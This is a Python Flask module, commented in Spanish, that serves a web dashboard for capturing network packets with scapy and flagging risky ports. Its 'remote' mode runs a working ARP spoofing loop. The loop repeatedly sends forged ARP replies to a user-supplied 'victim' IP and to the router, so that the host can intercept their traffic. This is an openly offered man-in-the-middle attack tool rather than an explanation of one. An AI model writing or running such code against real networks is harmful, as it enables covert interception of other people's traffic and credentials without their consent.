from flask import Blueprint, render_template, request, jsonify
import scapy.all as scapy
import threading
import time
from datetime import datetime

sniffer_bp = Blueprint('sniffer', __name__)
spoof_running = False

# Base de datos de vulnerabilidades para el reporte
VULN_DB = {
    "80": "HTTP - Tráfico sin cifrar (Riesgo de interceptación)",
    "21": "FTP - Transferencia insegura (Credenciales expuestas)",
    "445": "SMB - Puerto crítico (Riesgo de Ransomware/EternalBlue)",
    "8000": "Servidor de Desarrollo detectado (Exposición de Django/Python/Web)",
    "6379": "Redis DB detectada (Base de datos expuesta sin contraseña)",
    "3000": "Node.js App - Servidor de desarrollo expuesto",
    "3389": "RDP - Escritorio remoto (Blanco de fuerza bruta)"
}

def analizar_paquete_web(packet):
    timestamp = datetime.now().strftime("%H:%M:%S")
    puerto_detectado = ""
    
    if packet.haslayer(scapy.TCP):
        p_dest = str(packet[scapy.TCP].dport)
        p_orig = str(packet[scapy.TCP].sport)
        # Priorizamos el puerto que esté en VULN_DB
        puerto_detectado = p_dest if p_dest in VULN_DB else p_orig if p_orig in VULN_DB else p_dest
            
    elif packet.haslayer(scapy.UDP):
        puerto_detectado = str(packet[scapy.UDP].dport)

    if scapy.IP in packet:
        return {
            "texto": f"[{timestamp}] {packet[scapy.IP].src} -> {packet[scapy.IP].dst} | P: {puerto_detectado}",
            "puerto": puerto_detectado
        }
    return {"texto": packet.summary(), "puerto": ""}

def bucle_spoofing(victima_ip, router_ip):
    global spoof_running
    def get_mac(ip):
        try:
            ans = scapy.srp(scapy.Ether(dst="ff:ff:ff:ff:ff:ff")/scapy.ARP(pdst=ip), timeout=2, verbose=False)[0]
            return ans[0][1].hwsrc
        except: return None

    v_mac, r_mac = get_mac(victima_ip), get_mac(router_ip)
    if not v_mac or not r_mac:
        spoof_running = False
        return

    pkt_v = scapy.ARP(op=2, pdst=victima_ip, hwdst=v_mac, psrc=router_ip)
    pkt_r = scapy.ARP(op=2, pdst=router_ip, hwdst=r_mac, psrc=victima_ip)
    
    while spoof_running:
        scapy.send(pkt_v, verbose=False)
        scapy.send(pkt_r, verbose=False)
        time.sleep(2)

@sniffer_bp.route("/")
def index():
    return render_template("sniffer.html")

@sniffer_bp.route("/run", methods=["POST"])
def run():
    global spoof_running
    data = request.json
    interfaz = data.get("interfaz", "wlo1")
    protocolo = data.get("protocolo", "all")
    
    # Configuración de filtros BPF (Berkeley Packet Filter)
    bpf_filter = ""
    if protocolo == "tcp": bpf_filter = "tcp"
    elif protocolo == "udp": bpf_filter = "udp"
    elif protocolo == "http": bpf_filter = "tcp port 80 or tcp port 8000 or tcp port 8080"

    if data.get("modo") == "remoto" and not spoof_running:
        spoof_running = True
        threading.Thread(target=bucle_spoofing, args=(data.get("ip_victima"), data.get("ip_router")), daemon=True).start()

    try:
        # Captura con el filtro seleccionado
        captura = scapy.sniff(iface=interfaz, count=15, timeout=0.8, filter=bpf_filter)
        resultados = []
        for p in captura:
            info = analizar_paquete_web(p)
            resultados.append({
                "linea": info["texto"],
                "vuln": VULN_DB.get(info["puerto"], None),
                "puerto": info["puerto"]
            })
        return jsonify({"paquetes": resultados})
    except Exception as e:
        return jsonify({"error": str(e)})

@sniffer_bp.route("/stop", methods=["POST"])
def stop():
    global spoof_running
    spoof_running = False
    return jsonify({"status": "detenido"})